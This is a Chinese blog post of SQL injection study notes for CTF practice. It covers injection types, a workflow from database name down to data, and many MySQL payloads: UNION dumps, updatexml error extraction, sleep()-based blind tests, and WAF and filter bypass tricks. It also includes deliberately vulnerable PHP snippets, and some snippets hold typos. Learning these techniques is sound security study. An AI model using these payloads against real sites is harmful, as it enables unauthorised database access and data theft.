---
title: SQL注入学习笔记
published: 2026-12-18T17:30:00+08:00
description: 记录一些知识点，工具使用和例题。
tags: [学习,CTF]
category: 学习笔记
draft: false
---
# SQL学习笔记

>什么是SQL注入？

>SQL注入是一种将SQL代码插入或添加到应用(用户)的输入参数之中，之后将这些参数传给后台的SQL服务器加以解析并执行的攻击.攻击者能够修改SQL语句，该进程将与执行命令的组件拥有相同权限。

## 各种注入类型

### 数字型注入

判断: 
- id=1 与 id=2-1 返回结果相同
- 1 AND 1=1 , 1 AND 1=2
- ...
  
后端代码: 输入点“ $_GET['id'] ” 没有引号包裹。例如：`("SELECT name FROM table where id=".$_GET['id'])`

可以直接输入sql语句，例如：`id=1 select name,age from table`

### 字符型注入

与数字型相比，区别在于注入点附近有引号包裹。后端代码例如：`("SELECT name FROM table where id=' ".$_GET['id']." ' ")`

>MYSQL中，等号两边类型不一样，会强制类型转换。当数字与字符串比较时，字符串会转换成数字。'1a'->1,'a'->0

判断：
- id=2 与 id=2a 返回相同
- id=1'看报错信息，id=1'--正常，( id=1')--正常则可能存在括号包裹)
- 1' AND '1'='1 正常， 1' AND '1'='2异常
- ...

闭合引号，加上查询你语句，并注释后面语句。例如：`id=1%27select name,age from table%23`。这样拼接到后端的执行语句就是 `SELECT name FROM table where id='1'select name,age foem table%23'`

### 布尔盲注和时间盲注

**布尔盲注**：通过构造一个SQL条件，条件为真页面正常，条件为假页面异常，以此来逐个判断字符（可以用MYSQL自带的函数如substring(),mid(),substr()来截取字符）（也可判断长度，ASCII二分等等）。

```
id=1 AND substring(database(),1,1)=='a'

id=1 AND mid(database(),1,1)=='a'

id=1 AND substr(database(),1,1)=='a'
```

**时间盲注**:页面正常返回但是响应时间不同（利用数据库的延迟函数如sleep(),benchmark()），`id=1 or sleep(3)`,如果响应时间不同则条件为真，利用与布尔盲注类似。


### 报错注入

>有时为了方便开发者调试，有的网站会开启错误调试信息。如下面代码。此时，只要取法SQL语句的错误，就可以看到错误信息。
 ```php
$conn=mysql_connect("127.0.0.1","root","rooot","test")
$res=mysql_query($conn,"select name from table where id=' "$_GET['id']" ' " or var_dump(mysql_error($conn))
...   
 ```

**报错注入**就是通过错误信息输出查询结果。

MYSQL常见函数有updataxml(),extractvalue(),floor()+rand()+group by等,这些函数的触发方式不同。以updataxml()为例。

>updataxml()的语法:`UPDATEXML(XML_document, XPath_string, new_value)`。作用：在XML文档中按XPath查找节点，并用new_value替换节点内容，并更新XML片段。

当updatexml()的Xpath非法时，错误信息会包含部分出错的XPath表达式,所以可以将查询结果拼进Xpath，带出数据。常见形式：`updatexml(1,concat(0x7e,(select database()),0x7e),1)`

### 堆叠注入

后端代码类似:
```php
$db=new PDO("mysql:host=localhost:3306;dbname=test",'root,'root');
$sql="select name from table where id=' ".$_GET['id']." ' ";
try{
   foreach($db->query($sql) as $row){
     print_r($row);
   }
}
catch(PODException $e){
  echo $e->getMessage();
  die();
} 
```

此时可在闭合单引号后执行任意多条SQL语句，通过";"分隔。如`id=1;select database()`

## 注入点的探讨（挖个坑）

## 注入思路

大体上:数据库名->表名->列名-> 数据。（以下注入语句有MYSQL数据库为例）

### 爆库名
```
select database(); #当前默认库名
select schema();
select schema_name from information_schema.schemata; #所有库名

show databases;
show schemas; #show语句一般直接放进union select,更适合堆叠注入和独立查询或二次利用场景

union select 1,schema_name,3 from information_schema_schemata;
union select 1,database(),3; #union 联合查询，需确定回显位置

updataxml(1,concat(0x7e,(select database()),0x7e),1); #报错注入

substr((select database()),1,1)='a'; #布尔盲注

if(substr((select database()),1,1)='a',sleep(3),0) #时间盲注 

...;select database(); #堆叠注入
```

*爆表名和列名时联合查询，报错注入，布尔/时间盲注，堆叠注入语句相似，不特地列出*

### 爆表名
 ```
select table_name from information_schema.tables where table_schema=database();
select table_name from information_schema.tables where table_schema='目标库名';

show tables;
show tables from 目标库名;

select table_schema,table_name,column_name from information_schema.columns where column_name='已知列名';
select table_name from information_schema.columns where table_schema=database() and column_name='已知列名';
 ```

### 爆列名
```
select * from 表名;
select column_name from information_schema.columns where table_name='已知表名'; #纯数字表名需加``,如`123`

show tables from 已知表名;
show fields from 已知表名; #同义
show index from 已知表名;
show keys from 已知表名;
show tables from 已知表名 form 目标库名;
show create table 表名;

describe 已知表名;
desc 已知表名;
explain 已知表名; #等价于describe
```
>handler读表，适用于堆叠注入/多语句场景。基本语法
```
HANDLER tbl_name OPEN [AS alias];
HANDLER tbl_name READ index_name { = | >= | <= | < } (value1, value2, ...)[WHERE ...] [LIMIT ...];
HANDLER tbl_name READ index_name { FIRST | NEXT | PREV | LAST }[WHERE ...] [LIMIT ...];
HANDLER tbl_name CLOSE;
```
```
HANDLER users OPEN; #典型使用
HANDLER users READ FIRST;
HANDLER users READ NEXT;
HANDLER users CLOSE;
```

### 获取具体数据
```
union select 1,(select 列名 from 库名.表名 Limit 0,1),3; #可指定行 Limit 1,1 ; 加where 可按条件
union select 1,group_concat(列名,0x3a,列名2),3 from 库名.表名 Limit 0,1; #一次带出多列
union select 1,group_concat(列名 separator 0x3a),3 from 库名.表名; #一次带出多行
select count(*) from 库名.表名; #确认行数
```

## WAF绕过及一些限制绕过
- 双写绕过：SESELECTLECT
- 大小写绕过:SElect
- 正则匹配关键字"\bselect\b":"/*!50000select*/"绕过
- 替换了单/双引号，没有替换反斜杠:
  ```
  $sql="select * from tbl_name where id='可控1' and title='可控2' "
  #可构造这个语句，可控1的反斜杠转义了可控1后面的单引号，使得可控2逃逸出单引号限制
  $sql="select * from tbl_name where id='可控1\' and title=' or sleep(1)#' "
  ```
- *二次注入*: 开发者信任从数据库去除的数据是无害的。例如:`insert into table_ values(2, ' admin \'or\' 1','some_pass')`，当这个数据被使用时，如果不进行处理可能会变成`where usename= 'admin' or '1' `。
-**等价功能替换**

 - 过滤select:
 table 表名(MYSQL 8.0.19+),show语句，values语句，describe/explain等
 - 不局限于跑数据，考虑堆叠改表名
 - 过滤特殊字符
   - 单/双引号：admin 十六进制0x61646d696e,CHAR(97,100,109,105,110),CONCAT(CHAR(97),...),"admin",等等
   - 逗号: 盲注中 from 1 for 1,联合查询中 A join B。eg: `substr(str,1,1)`->`substr(str from 1 for 1)`, `limit offset,1` ->`limit 1 offset 0`,`in(1,2)`->`in(1) or in(2)`,`select  * from (select 1)a join (select 2)b`,group_concat的seperator可以用char()或HEX。
   - 逻辑运算符: and->&&,or->||,not-!,xor替代部分条件组合，if()/case when替代and链
   - < > =等: LIKE注入，REGEXP注入(可正则匹配)，REGEXP_LIKE注入(MYSQL 8,区分大小写),IN注入(例:substr(database(),1,1) in ('a','b')) ,between,...
   - *坑点：MYSQL默认字符串比较，LIKE，REGEXP，IN往往不区分大小写，取决于列的collation,解决方案：强制按二进制比较:BINARY substr(database(),1,1) IN ('a')*
   - 过滤空格: %0a,%0b,%0c,%0d,%09,%a0,/**/,/*!*/,(),+,%20,select\`1\`,等等
   - 编码/字符集:url编码，Unicode编码，字符集转换，十六进制字符串，base64

## 工具使用(待填)
## 例题（待填）



**参考文献**

1. 飞书0RAYS公开知识库
2. [ctfwiki-sql板块](https://ctf-wiki.org/web/sqli/)
3. NU1L战队编《从0到1的CTFer成长之路》sql注入章节





